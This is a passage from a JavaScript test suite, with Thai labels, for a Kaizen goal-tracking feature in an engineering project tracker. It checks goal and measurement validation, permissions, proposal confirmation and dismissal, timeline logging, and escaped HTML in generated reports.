     [G({ target: "10%" }), /ตัวเลขล้วน/], [G({ target: "9,5" }), /ตัวเลขล้วน/], [G({ target: "" }), /ตัวเลขล้วน/], [G({ target: "abc" }), /ตัวเลขล้วน/], [G({ target: -1 }), /ตัวเลขล้วน/],
     [G({ baseline: "x" }), /ตัวเลขล้วน/]
    ].forEach(([p, re]) => assert.throws(() => Q.g.apiEngSaveGoal("lead", p), re, JSON.stringify(p)));
    assert.strictEqual(goalRows(), 2, "ข้อมูลผิดต้องไม่เขียนชีต");
    // โปรเจคที่ยกเลิกแล้ว
    const pidX = J(Q.g.apiEngSaveProject("eng1", P({ name: "จะยกเลิก" })))["รหัสโปรเจค"];
    Q.g.apiEngSaveProject("eng1", P({ id: pidX, name: "จะยกเลิก", status: "ยกเลิก", reason: "เลิกทำ" }));
    assert.throws(() => Q.g.apiEngSaveGoal("eng1", G({ project: pidX })), /ยกเลิกแล้ว/);

    // ตั้งซ้ำ = แก้เป้ารอบปัจจุบัน (ไม่สร้างรอบ 2) · ค่าทศนิยมเก็บตามจริง
    const g1b = J(Q.g.apiEngSaveGoal("eng1", G({ target: 9.5 })));
    assert.deepStrictEqual([g1b["รอบ"], g1b["เป้า"], g1b["รหัสรอบ"], goalRows()], [1, 9.5, pid + "#1", 2]);
    assert.ok(J(Q.g.apiEngLog("lead", pid)).some((x) => x["ชนิด"] === "แก้เป้า" && /เป้า: 10 → 9.5/.test(x["ข้อความ"])), "แก้เป้าลงไทม์ไลน์");
    // มีผลวัดแล้ว แก้ทิศทาง/แหล่งค่าไม่ได้ (แก้เป้าได้)
    Q.g.rdSheet_("ENG-ผลวัด", Q.g.ENGMEAS_HEAD).appendRow([pid + "|2026-11", pid, 1, "2026-11", 9, 10, "ผ่าน", "กรอกเอง", "", "วิศวกรหนึ่ง", "2026-12-03T00:00:00Z"]);
    assert.throws(() => Q.g.apiEngSaveGoal("eng1", G({ dir: "เพิ่ม" })), /มีผลวัดแล้ว/);
    assert.throws(() => Q.g.apiEngSaveGoal("eng1", G({ source: "กรอกเอง" })), /มีผลวัดแล้ว/);
    assert.strictEqual(J(Q.g.apiEngSaveGoal("eng1", G({ target: 9 })))["เป้า"], 9);

    // บอร์ด: goals / meas / kz / kzDismissed / opts.kz
    const b = J(Q.g.apiEngBoard("eng1"));
    assert.deepStrictEqual([b.goals.length, b.meas.length, typeof b.kzDismissed, b.opts.kz.dirs, b.opts.kz.sources.length, b.opts.kz.groups], [1, 1, "number", ["ลด", "เพิ่ม"], 5, ["", "เครื่องจักรหลัก", "เครื่องจักรรอง"]]);
    assert.ok(b.kz[pid] && b.kz[pid].rounds === 1 && b.kz[pid].last["เดือน"] === "2026-11" && !b.kz[pidNoMach], "kz ของโปรเจคที่มีเป้าเท่านั้น");
    // โปรเจควางแผน: เลยกำหนดแค่ไหนก็ไม่ขึ้น 'ค้างวัด' (Review Focus 5)
    Q.g.rdToday_ = () => "2027-03-01";
    const late = J(Q.g.apiEngBoard("eng1")).kz[pid];
    assert.ok(late.state !== "ค้างวัด" && late.ev.overdue === false && late.ev.missing.length === 0, "วางแผนอยู่ ไม่ขึ้นค้างวัด: " + late.state);
    Q.g.rdToday_ = () => "2026-10-21";

    // ออกจากสถานะ วางแผน → ย้ายเดือนเริ่มวัดไปเดือนเต็มถัดไป (เฉพาะที่ยังไม่มีผลวัด)
    const pidM = J(Q.g.apiEngSaveProject("eng1", P({ name: "ย้ายเริ่มวัด", machine: "UV 1" })))["รหัสโปรเจค"];
    Q.g.apiEngSaveGoal("eng1", G({ project: pidM }));
    const startOf = (id) => J(Q.g.apiEngBoard("eng1")).goals.find((x) => x["รหัสโปรเจค"] === id)["เริ่มวัดเดือน"];
    assert.strictEqual(startOf(pidM), "2026-11");
    Q.g.rdToday_ = () => "2026-12-03";
    Q.g.apiEngSaveProject("eng1", P({ id: pidM, name: "ย้ายเริ่มวัด", machine: "UV 1", status: "กำลังทำ" }));
    assert.strictEqual(startOf(pidM), "2027-01", "เริ่มกำลังทำเดือนธ.ค. → เริ่มวัดเดือนม.ค. ไม่ขึ้นค้างวัดย้อนหลัง");
    // มีผลวัดแล้วไม่ย้าย
    Q.g.rdToday_ = () => "2026-10-21";
    const pidK = J(Q.g.apiEngSaveProject("eng1", P({ name: "มีผลวัดแล้ว", machine: "UV 1" })))["รหัสโปรเจค"];
    Q.g.apiEngSaveGoal("eng1", G({ project: pidK }));
    Q.g.rdSheet_("ENG-ผลวัด", Q.g.ENGMEAS_HEAD).appendRow([pidK + "|2026-11", pidK, 1, "2026-11", 9, 10, "ผ่าน", "กรอกเอง", "", "วิศวกรหนึ่ง", "2026-12-03T00:00:00Z"]);
    Q.g.rdToday_ = () => "2026-12-20";
    Q.g.apiEngSaveProject("eng1", P({ id: pidK, name: "มีผลวัดแล้ว", machine: "UV 1", status: "กำลังทำ" }));
    assert.strictEqual(startOf(pidK), "2026-11", "มีผลวัดแล้วไม่ย้ายเดือนเริ่มวัด");
  }

  // ═══ Kaizen: บันทึกผลวัด (Task 3) ═══
  {
    const Q = mk();
    Q.g.cfg_ = (k, d) => d;
    const mkGoal = (tk, project, extra) => Q.g.apiEngSaveGoal(tk, Object.assign({ project, metric: "Downtime", unit: "%", dir: "ลด", source: "กรอกเอง", group: "", baseline: 15, target: 10 }, extra));
    const pid = J(Q.g.apiEngSaveProject("eng1", P({ status: "กำลังทำ", machine: "UV 1" })))["รหัสโปรเจค"];
    mkGoal("eng1", pid);                       // เริ่มวัด 2026-11 (mock วันนี้ 2026-10-21)
    const M = (extra) => Object.assign({ project: pid, month: "2026-11", value: 9, source: "กรอกเอง", note: "ทดสอบ" }, extra);
    const measRows = () => (Q.sheets["ENG-ผลวัด"] ? Q.sheets["ENG-ผลวัด"].data.length : 0);
    Q.g.rdToday_ = () => "2026-12-03";
    ["tech", "mt", "tv", "nobody"].forEach((tk) => assert.throws(() => Q.g.apiEngSaveMeasure(tk, M()), /วิศวกรและผู้จัดการ|TV|เข้าสู่ระบบ/, "measure " + tk));
    assert.strictEqual(measRows(), 0);
    assert.throws(() => Q.g.apiEngSaveMeasure("eng2", M()), /แก้ได้เฉพาะโปรเจคของตัวเอง/, "วิศวกรบันทึกของโปรเจคคนอื่นไม่ได้");

    // บันทึกเดือน 11 ค่า 9 กับเป้า ≤ 10 → ผ่าน + เสนอปิด
    const r1 = J(Q.g.apiEngSaveMeasure("eng1", M()));
    assert.deepStrictEqual([r1.meas["รหัสผลวัด"], r1.meas["รอบ"], r1.meas["เดือน"], r1.meas["ค่า"], r1.meas["เป้า"], r1.meas["ผ่าน"], r1.meas["แหล่งค่า"], r1.meas["บันทึกโดย"]], [pid + "|2026-11", 1, "2026-11", 9, 10, "ผ่าน", "กรอกเอง", "วิศวกรหนึ่ง"]);
    assert.strictEqual(r1.kz.ev.proposal.kind, "close");
    assert.strictEqual(r1.kz.state, "รอยืนยัน");
    assert.ok(Q.audits.some((x) => x.a === "ผลวัด Kaizen (เพิ่ม)"), "ลง Audit");
    const lg = J(Q.g.apiEngLog("lead", pid)).filter((x) => x["ชนิด"] === "วัดผล").pop();
    assert.ok(lg && /2026-11/.test(lg["ข้อความ"]) && /9/.test(lg["ข้อความ"]) && /≤ ?10/.test(lg["ข้อความ"]) && /ผ่าน/.test(lg["ข้อความ"]), "ไทม์ไลน์ชนิด 'วัดผล': " + (lg && lg["ข้อความ"]));
    // ผู้จัดการบันทึกแทนได้
    assert.ok(J(Q.g.apiEngSaveMeasure("lead", M({ value: 9.5 }))).meas["ค่า"] === 9.5, "ทศนิยมเก็บตามจริง · ผู้จัดการบันทึกแทนได้");
    // เดือนซ้ำ = แก้ค่าเดิม ไม่เพิ่มแถว ลง Audit; แก้เป้าทีหลังไม่เปลี่ยนผลของเดือนเก่าที่ไม่ได้แตะ
    const rowsBefore = measRows();
    const r2 = J(Q.g.apiEngSaveMeasure("eng1", M({ value: 12 })));
    assert.deepStrictEqual([measRows(), r2.meas["ผ่าน"]], [rowsBefore, "ไม่ผ่าน"], "เดือนซ้ำแก้ค่าเดิม");
    assert.ok(Q.audits.some((x) => x.a === "ผลวัด Kaizen (แก้)"));
    Q.g.rdToday_ = () => "2027-01-03";
    Q.g.apiEngSaveMeasure("eng1", M({ month: "2026-12", value: 8 }));
    Q.g.apiEngSaveGoal("eng1", { project: pid, metric: "Downtime", unit: "%", dir: "ลด", source: "กรอกเอง", group: "", baseline: 15, target: 9 });
    const stored = J(Q.g.apiEngBoard("eng1")).meas;
    assert.deepStrictEqual(stored.filter((x) => x["เดือน"] === "2026-12").map((x) => [x["เป้า"], x["ผ่าน"]]), [[10, "ผ่าน"]], "เดือนเก่าคงเป้า ณ ตอนบันทึก แม้ภายหลังแก้เป้า");
    Q.g.rdToday_ = () => "2026-12-03";

    // ปฏิเสธ: ไม่เขียนชีต
    const n0 = measRows();
    [[M({ month: "2026-12" }), /วัดได้หลังสิ้นเดือน/], [M({ month: "2027-02" }), /วัดได้หลังสิ้นเดือน/], [M({ month: "2026-10" }), /ก่อนเริ่มวัด/],
     [M({ month: "2026-1" }), /ปปปป-ดด/], [M({ month: "11/2026" }), /ปปปป-ดด/], [M({ month: "" }), /ต้องระบุเดือน/],
     [M({ value: "10%" }), /ตัวเลขล้วน/], [M({ value: "9,5" }), /ตัวเลขล้วน/], [M({ value: "" }), /ตัวเลขล้วน/], [M({ value: "abc" }), /ตัวเลขล้วน/], [M({ value: -1 }), /ตัวเลขล้วน/],
     [M({ project: "ENG-P-26-99" }), /ไม่พบโปรเจค/]
    ].forEach(([p, re]) => assert.throws(() => Q.g.apiEngSaveMeasure("eng1", p), re, JSON.stringify(p)));
    assert.strictEqual(measRows(), n0, "ข้อมูลผิดต้องไม่เขียนชีต");
    // โปรเจคไม่มีเป้า · โปรเจคยกเลิก · รอบที่จบแล้ว
    const pidNo = J(Q.g.apiEngSaveProject("eng1", P({ name: "ไม่มีเป้า", status: "กำลังทำ" })))["รหัสโปรเจค"];
    assert.throws(() => Q.g.apiEngSaveMeasure("eng1", M({ project: pidNo })), /ยังไม่มีเป้า/);
    const pidC = J(Q.g.apiEngSaveProject("eng1", P({ name: "จะยกเลิก", status: "กำลังทำ" })))["รหัสโปรเจค"];
    mkGoal("eng1", pidC);
    Q.g.apiEngSaveProject("eng1", P({ id: pidC, name: "จะยกเลิก", status: "ยกเลิก", reason: "เลิกทำ" }));
    assert.throws(() => Q.g.apiEngSaveMeasure("eng1", M({ project: pidC })), /ยกเลิกแล้ว/);
    const pidE = J(Q.g.apiEngSaveProject("eng1", P({ name: "จบรอบ", status: "กำลังทำ" })))["รหัสโปรเจค"];
    mkGoal("eng1", pidE);
    const gs = Q.sheets["ENG-รอบเป้า"].data, ph = gs[0].indexOf("ระยะ");
    gs.find((r) => r[0] === pidE + "#1")[ph] = "จบรอบ";
    assert.throws(() => Q.g.apiEngSaveMeasure("eng1", M({ project: pidE })), /จบแล้ว/);

    // ทิศทาง เพิ่ม: 91 ผ่านเป้า ≥ 90 · 89 ไม่ผ่าน
    const pidU = J(Q.g.apiEngSaveProject("eng1", P({ name: "เพิ่ม", status: "กำลังทำ" })))["รหัสโปรเจค"];
    Q.g.rdToday_ = () => "2026-10-21";
    mkGoal("eng1", pidU, { dir: "เพิ่ม", target: 90, baseline: 80, metric: "Uptime" });
    Q.g.rdToday_ = () => "2027-01-03";
    assert.strictEqual(J(Q.g.apiEngSaveMeasure("eng1", M({ project: pidU, value: 91 }))).meas["ผ่าน"], "ผ่าน");
    assert.strictEqual(J(Q.g.apiEngSaveMeasure("eng1", M({ project: pidU, month: "2026-12", value: 89 }))).meas["ผ่าน"], "ไม่ผ่าน");
  }

  // ═══ Kaizen: ยืนยัน/ปฏิเสธข้อเสนอ (Task 4) — เดินตามเกณฑ์ตรวจรับของ spec ═══
  {
    const Q = mk();
    Q.g.cfg_ = (k, d) => d;
    const today = (d) => { Q.g.rdToday_ = () => d; };
    const board = () => J(Q.g.apiEngBoard("lead"));
    const proj = (id) => board().projects.find((x) => x["รหัสโปรเจค"] === id);
    const goalOf = (id, round) => board().goals.find((x) => x["รหัสโปรเจค"] === id && Number(x["รอบ"]) === round);
    const ACT = (tk, extra) => Q.g.apiEngKzAct(tk, Object.assign({ project: pid }, extra));
    const MEAS = (month, value, tk = "eng1") => Q.g.apiEngSaveMeasure(tk, { project: pid, month, value, source: "กรอกเอง", note: "" });
    const logs = (id = pid) => J(Q.g.apiEngLog("lead", id));
    const pid = J(Q.g.apiEngSaveProject("eng1", P({ status: "กำลังทำ", machine: "UV 1" })))["รหัสโปรเจค"];
    Q.g.apiEngSaveGoal("eng1", { project: pid, metric: "Downtime", unit: "%", dir: "ลด", source: "กรอกเอง", group: "", baseline: 15, target: 10 });

    today("2026-12-03");
    MEAS("2026-11", 9);
    assert.strictEqual(board().kz[pid].ev.proposal.kind, "close");
    ["tech", "mt", "tv", "nobody"].forEach((tk) => assert.throws(() => ACT(tk, { kind: "close", act: "confirm" }), /วิศวกรและผู้จัดการ|TV|เข้าสู่ระบบ/, "act " + tk));
    assert.throws(() => ACT("eng2", { kind: "close", act: "confirm" }), /แก้ได้เฉพาะโปรเจคของตัวเอง/);
    assert.throws(() => ACT("eng1", { kind: "raise", act: "confirm", target: 9 }), /ไม่เป็นปัจจุบันแล้ว/, "ข้อเสนอผิดชนิด = เก่า");
    assert.throws(() => ACT("eng1", { kind: "close", act: "ไม่รู้จัก" }), /ไม่ถูกต้อง/);

    // ปฏิเสธ: ต้องมีเหตุผล · หายจากรายการ · นับจำนวนที่ถูกปฏิเสธ · เดือนใหม่กลับมาเสนอ
    assert.throws(() => ACT("eng1", { kind: "close", act: "dismiss" }), /เหตุผล/);
    assert.throws(() => ACT("eng1", { kind: "close", act: "dismiss", reason: "ก" }), /เหตุผล/);
    ACT("eng1", { kind: "close", act: "dismiss", reason: "ค่าเดือนนี้ผิดปกติ เครื่องหยุดซ่อมใหญ่" });
    assert.strictEqual(board().kz[pid].ev.proposal, null);
    assert.strictEqual(board().kzDismissed, 1);
    assert.ok(logs().some((x) => x["ชนิด"] === "ปฏิเสธข้อเสนอ" && /เครื่องหยุดซ่อมใหญ่/.test(x["ข้อความ"]) && x["ผู้บันทึก"] === "วิศวกรหนึ่ง"), "ปฏิเสธลงไทม์ไลน์พร้อมเหตุผลและชื่อผู้กด");
    today("2027-01-03");
    MEAS("2026-12", 9);
    assert.deepStrictEqual([board().kz[pid].ev.proposal.kind, board().kz[pid].ev.proposal.month], ["close", "2026-12"]);

    // ยืนยันปิด (รอบ 1): สถานะโปรเจค = เสร็จ มีเวลาจบ · รอบ = ติดตามผล ถึงเป้า 2026-12
    ACT("eng1", { kind: "close", act: "confirm" });
    const doneAt = proj(pid)["เสร็จเมื่อ"];
    assert.deepStrictEqual([proj(pid)["สถานะ"], !!doneAt, goalOf(pid, 1)["ระยะ"], goalOf(pid, 1)["ถึงเป้าเดือน"], goalOf(pid, 1)["นับตั้งแต่เดือน"]], ["เสร็จ", true, "ติดตามผล", "2026-12", "2026-12"]);
    assert.ok(logs().some((x) => x["ชนิด"] === "ถึงเป้า" && x["ผู้บันทึก"] === "วิศวกรหนึ่ง") && logs().some((x) => x["ชนิด"] === "เปลี่ยนสถานะ"), "ลงไทม์ไลน์ ถึงเป้า + เปลี่ยนสถานะ");
    // กดยืนยันซ้ำ = ข้อเสนอเก่า ไม่ทำซ้ำ ไม่ลงไทม์ไลน์เพิ่ม (Review Focus 4)
    const nLog = logs().length;
    assert.throws(() => ACT("eng1", { kind: "close", act: "confirm" }), /ไม่เป็นปัจจุบันแล้ว/);
    assert.strictEqual(logs().length, nLog);
    // โปรเจคที่วิศวกรกด "เสร็จ" เองไว้ก่อน: ยืนยันปิดแล้ววันที่จบเดิมไม่ขยับ
    const pidD = J(Q.g.apiEngSaveProject("eng1", P({ name: "เสร็จเองก่อน", status: "เสร็จ", machine: "UV 1" })))["รหัสโปรเจค"];
    today("2026-10-21");
    Q.g.apiEngSaveGoal("eng1", { project: pidD, metric: "X", unit: "", dir: "ลด", source: "กรอกเอง", group: "", baseline: 5, target: 3 });
    const doneD = proj(pidD)["เสร็จเมื่อ"];
    today("2026-12-03");
    Q.g.apiEngSaveMeasure("eng1", { project: pidD, month: "2026-11", value: 2, source: "กรอกเอง", note: "" });
    Q.g.apiEngKzAct("eng1", { project: pidD, kind: "close", act: "confirm" });
    assert.strictEqual(proj(pidD)["เสร็จเมื่อ"], doneD, "สถานะเป็นเสร็จอยู่แล้ว ไม่แตะวันที่");

    // นิ่ง 3 เดือน (12, 01, 02) → เสนอเป้าใหม่ · เป้าใหม่ต้องเข้มกว่าและเป็นตัวเลข
    today("2027-02-03"); MEAS("2027-01", 9);
    today("2027-03-03"); MEAS("2027-02", 8);
    assert.deepStrictEqual([board().kz[pid].ev.proposal.kind, board().kz[pid].ev.proposal.month], ["raise", "2027-02"]);
    assert.throws(() => ACT("eng1", { kind: "raise", act: "confirm", target: 10 }), /เป้าใหม่ต้องเข้มกว่าเป้าเดิม/);
    assert.throws(() => ACT("eng1", { kind: "raise", act: "confirm", target: 11 }), /เป้าใหม่ต้องเข้มกว่าเป้าเดิม/);
    assert.throws(() => ACT("eng1", { kind: "raise", act: "confirm", target: "abc" }), /ตัวเลขล้วน/);
    assert.throws(() => ACT("eng1", { kind: "raise", act: "confirm" }), /ตัวเลขล้วน/);
    assert.strictEqual(board().goals.filter((x) => x["รหัสโปรเจค"] === pid).length, 1, "ค่าผิดไม่สร้างรอบ");
    ACT("eng1", { kind: "raise", act: "confirm", target: 9 });
    const g2 = goalOf(pid, 2);
    assert.deepStrictEqual([g2["รหัสรอบ"], g2["เป้า"], g2["ค่าก่อนทำ"], g2["ระยะ"], g2["เริ่มวัดเดือน"], g2["ทิศทาง"], goalOf(pid, 1)["ระยะ"], proj(pid)["สถานะ"], proj(pid)["เสร็จเมื่อ"]],
      [pid + "#2", 9, 8, "กำลังปรับปรุง", "2027-04", "ลด", "จบรอบ", "เสร็จ", doneAt], "รอบ 2 เป้า 9 · รอบ 1 จบรอบ · สถานะและวันจบของโปรเจคไม่เปลี่ยน");
    assert.throws(() => ACT("eng1", { kind: "raise", act: "confirm", target: 8 }), /ไม่เป็นปัจจุบันแล้ว/, "ยืนยันเป้าใหม่ซ้ำไม่สร้างรอบ 3");

    // รอบ 2: ผล 11 แล้ว 15 (เกินเป้าเดิม 10 สองเดือนติด) → เสนอดึงกลับ → ยืนยัน
    today("2027-05-03"); MEAS("2027-04", 11);
    today("2027-06-03"); MEAS("2027-05", 15);
    const pb = board().kz[pid].ev.proposal;
    assert.deepStrictEqual([pb.kind, pb.month], ["pullback", "2027-05"]);
    ACT("eng1", { kind: "pullback", act: "confirm" });
    const review = () => board().tasks.filter((t) => /^ทบทวนวิธีปรับปรุง \(รอบ 2\)/.test(t["ชื่องาน"]));
    assert.deepStrictEqual([goalOf(pid, 2)["ระยะ"], goalOf(pid, 2)["นับตั้งแต่เดือน"], proj(pid)["สถานะ"], proj(pid)["เสร็จเมื่อ"]], ["ทบทวน", "2027-06", "เสร็จ", doneAt], "ดึงกลับ: ระยะทบทวน สถานะโปรเจคคง เสร็จเมื่อเดิม");
    assert.deepStrictEqual([review().length, review()[0]["รหัสโปรเจค"], review()[0]["ผู้รับผิดชอบ"], review()[0]["สถานะ"], review()[0]["ความสำคัญ"]], [1, pid, "วิศวกรหนึ่ง", "ยังไม่เริ่ม", "ด่วน"]);
    assert.ok(logs().some((x) => /ถอยหลัง/.test(x["ข้อความ"]) && /ดึงกลับ/.test(x["ชนิด"] + x["ข้อความ"])), "เหตุผลและค่าอยู่ในไทม์ไลน์");
    assert.throws(() => ACT("eng1", { kind: "pullback", act: "confirm" }), /ไม่เป็นปัจจุบันแล้ว/);
    assert.strictEqual(review().length, 1, "กดซ้ำไม่สร้างงานทบทวนที่สอง");

    // ทบทวนแล้วเดือนถัดไปผ่านเป้า → เสนอกลับสู่ติดตามผล (ผู้จัดการกดแทนได้)
    today("2027-07-03"); MEAS("2027-06", 8);
    assert.strictEqual(board().kz[pid].ev.proposal.kind, "resume");
    Q.g.apiEngKzAct("lead", { project: pid, kind: "resume", act: "confirm" });
    assert.deepStrictEqual([goalOf(pid, 2)["ระยะ"], goalOf(pid, 2)["นับตั้งแต่เดือน"], goalOf(pid, 2)["ถึงเป้าเดือน"]], ["ติดตามผล", "2027-06", "2027-06"]);
    assert.ok(logs().some((x) => x["ผู้บันทึก"] === "ผู้จัดการ" && /กลับสู่ติดตามผล|ติดตามผล/.test(x["ข้อความ"])), "ผู้กระทำในไทม์ไลน์ = ผู้จัดการที่กด");
    // ตั้ง/วัดกันได้: ไม่มีทางลบ
    assert.ok(!/deleteRow|clearContent/.test(Q.g.apiEngKzAct.toString()), "ไม่มีทางลบ");
  }

  // ═══ Kaizen ในรายงานประเมิน (Task 8): ส่วน "ผลลัพธ์ Kaizen" · ตัวเลขเดิมไม่เปลี่ยนแม้โปรเจคถูกดึงกลับทบทวน ═══
  {
    const Q = mk();
    Q.g.cfg_ = (k, d) => d;
    let html = "";
    Q.g.Utilities = { newBlob: (h) => { html = h; return { getAs: () => ({ setName: (n) => ({ getName: () => n, getBytes: () => [1] }) }) }; }, base64Encode: () => "AQ==" };
    const today = (d) => { Q.g.rdToday_ = () => d; };
    const pid = J(Q.g.apiEngSaveProject("eng1", P({ name: "ลด <i>Downtime</i>", status: "กำลังทำ", machine: "UV 1" })))["รหัสโปรเจค"];
    const pidNo = J(Q.g.apiEngSaveProject("eng1", P({ name: "ไม่มีเป้า", status: "กำลังทำ" })))["รหัสโปรเจค"];
    Q.g.apiEngSaveGoal("eng1", { project: pid, metric: "Downtime <b>X</b>", unit: "%", dir: "ลด", source: "กรอกเอง", group: "", baseline: 15, target: 10 });
    const MEAS = (m, v) => Q.g.apiEngSaveMeasure("eng1", { project: pid, month: m, value: v, source: "กรอกเอง", note: "" });
    const ACT = (kind) => Q.g.apiEngKzAct("eng1", { project: pid, kind, act: "confirm" });
    const RPT = (opt) => J(Q.g.apiEngReportData("eng1", Object.assign({ from: "2026-01-01", to: "2026-12-31" }, opt)));
    today("2026-12-03"); MEAS("2026-11", 9); ACT("close");
    let d = RPT();
    assert.deepStrictEqual(d.kaizen.map((k) => [k.id, k.baseline, k.latest, k.latestMonth, k.target, k.rounds, k.firstReached, k.phase, k.dir, k.unit]), [[pid, 15, 9, "2026-11", 10, 1, "2026-11", "ติดตามผล", "ลด", "%"]], "ส่วน Kaizen: ก่อนทำ→ล่าสุด→เป้า รอบ ถึงเป้าครั้งแรก ระยะ");
    assert.ok(!d.kaizen.some((k) => k.id === pidNo), "โปรเจคที่ไม่มีเป้าไม่โผล่");
    const before = JSON.stringify([d.summary, d.projectCount, d.projectDone, d.projects.map((p) => [p.id, p.status, p.doneDay])]);
    // ผลไม่นิ่งหลังจบ: เกินเป้า 2 เดือนติด → ดึงกลับทบทวน — ตัวเลขเดิมของรายงานต้องเท่าเดิม
    today("2027-01-03"); MEAS("2026-12", 12);
    today("2027-02-03"); MEAS("2027-01", 12);
    ACT("pullback");
    d = RPT();
    assert.strictEqual(JSON.stringify([d.summary, d.projectCount, d.projectDone, d.projects.map((p) => [p.id, p.status, p.doneDay])]), before, "ดึงกลับทบทวนแล้ว ตัวเลขเสร็จ/ตรงเวลา/วันที่จบของรายงานเดิมต้องไม่เปลี่ยน");
    assert.strictEqual(d.kaizen[0].phase, "ทบทวน");
    assert.strictEqual(d.kaizen[0].firstReached, "2026-11", "ถึงเป้าครั้งแรกคงเดิม");
    // ช่วงรายงานจำกัด "ล่าสุด" ที่เดือนไม่เกินสิ้นช่วง (ไม่ดึงผลหลังช่วงมาโชว์)
    assert.strictEqual(RPT({ from: "2026-01-01", to: "2026-11-30" }).kaizen[0].latest, 9);
    // โปรเจคที่ขึ้นรอบ 2 แล้ว: ก่อนทำ/ถึงเป้าครั้งแรก = ของรอบ 1 · เป้า/รอบ = ปัจจุบัน
    const pid2 = J(Q.g.apiEngSaveProject("eng1", P({ name: "รอบสอง", status: "กำลังทำ", machine: "UV 1" })))["รหัสโปรเจค"];
    today("2026-10-21");
    Q.g.apiEngSaveGoal("eng1", { project: pid2, metric: "Y", unit: "%", dir: "ลด", source: "กรอกเอง", group: "", baseline: 15, target: 10 });
    const M2 = (m, v) => Q.g.apiEngSaveMeasure("eng1", { project: pid2, month: m, value: v, source: "กรอกเอง", note: "" });
    const A2 = (kind, extra) => Q.g.apiEngKzAct("eng1", Object.assign({ project: pid2, kind, act: "confirm" }, extra));
    today("2026-12-03"); M2("2026-11", 9); A2("close");
    today("2027-01-03"); M2("2026-12", 9);
    today("2027-02-03"); M2("2027-01", 8); A2("raise", { target: 9 });
    const k2 = RPT({ from: "2026-01-01", to: "2027-12-31" }).kaizen.find((k) => k.id === pid2);
    assert.deepStrictEqual([k2.baseline, k2.target, k2.rounds, k2.firstReached, k2.latest, k2.phase], [15, 9, 2, "2026-11", 8, "กำลังปรับปรุง"], "รอบ 2: ก่อนทำและถึงเป้าครั้งแรกเป็นของรอบ 1");
    today("2027-02-03");
    // PDF: หัวข้อ + escape + นิยาม · Excel/PDF ใช้ข้อมูลชุดเดียวกัน
    Q.g.apiEngReportPdf("eng1", { from: "2026-01-01", to: "2026-12-31" });
    assert.ok(/<h2>5\. ผลลัพธ์ Kaizen<\/h2>/.test(html) && /Downtime &lt;b&gt;X&lt;\/b&gt;/.test(html) && !/<b>X<\/b>/.test(html) && /15 → 12 → 10 %/.test(html) && /ล่าสุดเดือน 2026-12/.test(html) && /ถึงเป้าเดือน/.test(html), "PDF มีส่วน Kaizen และ escape");
    assert.ok(d.defs.some((x) => /ถึงเป้าเดือน/.test(x) && /ไม่เปลี่ยนแม้โปรเจคถูกดึงกลับ/.test(x)), "นิยามถึงเป้าเดือนพิมพ์ท้ายรายงาน");
    // ไม่มีโปรเจคที่ตั้งเป้าเลย: ไม่มีหัวข้อ Kaizen
    const Q2 = mk(); Q2.g.cfg_ = (k, dd) => dd; let h2 = "";
    Q2.g.Utilities = { newBlob: (h) => { h2 = h; return { getAs: () => ({ setName: (n) => ({ getName: () => n, getBytes: () => [1] }) }) }; }, base64Encode: () => "AQ==" };
    Q2.g.apiEngSaveProject("eng1", P({ status: "กำลังทำ" }));
    assert.strictEqual(J(Q2.g.apiEngReportData("eng1", { from: "2026-01-01", to: "2026-12-31" })).kaizen.length, 0);
    Q2.g.apiEngReportPdf("eng1", { from: "2026-01-01", to: "2026-12-31" });
    assert.ok(!/<h2>5\. ผลลัพธ์ Kaizen<\/h2>/.test(h2), "ไม่มีโปรเจคที่ตั้งเป้า = ไม่มีหัวข้อ Kaizen (นิยามท้ายรายงานยังพิมพ์ตามปกติ)");
  }

  // ═══ Kaizen: แก้ตามผลตรวจรอบสุดท้าย (race · ลำดับที่ล้มได้ · เป้าห้ามผ่อนเงียบ ๆ · เจ้าของลาออก · รายงานเครดิต) ═══
  {
    const Q = mk();
    Q.g.cfg_ = (k, d) => d;
    const today = (d) => { Q.g.rdToday_ = () => d; };
    Q.g.Utilities = { newBlob: (h) => { Q.__html = h; return { getAs: () => ({ setName: (n) => ({ getName: () => n, getBytes: () => [1] }) }) }; }, base64Encode: () => "AQ==" };
    const board = () => J(Q.g.apiEngBoard("lead"));
    const goalRows = (id) => board().goals.filter((x) => x["รหัสโปรเจค"] === id);
    const logsOf = (id) => J(Q.g.apiEngLog("lead", id));
    const stale = (snap, f) => { const real = Q.g.kzBoard_; Q.g.kzBoard_ = () => snap; try { return f(); } finally { Q.g.kzBoard_ = real; } };   // จำลองหน้าจอที่สอง: เห็นข้อเสนอเก่า
    const mkProj = (owner, tk = "eng1") => {
      today("2026-10-21");
      const id = J(Q.g.apiEngSaveProject(tk, P({ status: "กำลังทำ", machine: "UV 1", owner: owner || "วิศวกรหนึ่ง" })))["รหัสโปรเจค"];
      Q.g.apiEngSaveGoal(tk, { project: id, metric: "Downtime", unit: "%", dir: "ลด", source: "กรอกเอง", group: "", baseline: 15, target: 10 });
      return id;
    };
    const M = (id, month, value, tk = "eng1") => Q.g.apiEngSaveMeasure(tk, { project: id, month, value, source: "กรอกเอง", note: "" });
    const A = (id, kind, act, extra, tk = "eng1") => Q.g.apiEngKzAct(tk, Object.assign({ project: id, kind, act }, extra));

    // — race: ข้อเสนอเก่าที่ผ่านด่านตรวจแรกมาแล้ว ต้องถูกกั้นตอนเขียน (CAS ในล็อก) · ไม่มีแถวรอบซ้ำ ไม่มีงานทบทวนซ้ำ —
    const id = mkProj();
    today("2027-02-03"); M(id, "2026-11", 9); M(id, "2026-12", 9); M(id, "2027-01", 8);
    const snapClose = Q.g.kzBoard_("2027-02-03");
    A(id, "close", "confirm");
    const nLog = logsOf(id).length;
    assert.throws(() => stale(snapClose, () => A(id, "close", "confirm")), /ไม่เป็นปัจจุบันแล้ว/, "ยืนยันปิดซ้ำจากหน้าจอเก่า");
    assert.throws(() => stale(snapClose, () => A(id, "close", "dismiss", { reason: "ทดสอบ" })), /ไม่เป็นปัจจุบันแล้ว/, "ปฏิเสธจากหน้าจอเก่า");
    assert.strictEqual(logsOf(id).length, nLog, "ข้อเสนอเก่าไม่ลงไทม์ไลน์");
    const snapRaise = Q.g.kzBoard_("2027-02-03");
    assert.strictEqual(snapRaise[id].ev.proposal.kind, "raise");
    A(id, "raise", "confirm", { target: 9 });
    assert.throws(() => stale(snapRaise, () => A(id, "raise", "confirm", { target: 8 })), /ไม่เป็นปัจจุบันแล้ว/, "ยืนยันเป้าใหม่ซ้ำจากหน้าจอเก่า");
    assert.deepStrictEqual(goalRows(id).map((x) => x["รอบ"]), [1, 2], "ไม่มีแถวรอบ 2 ซ้ำ (ซ้ำ = โปรเจคค้างถาวร)");
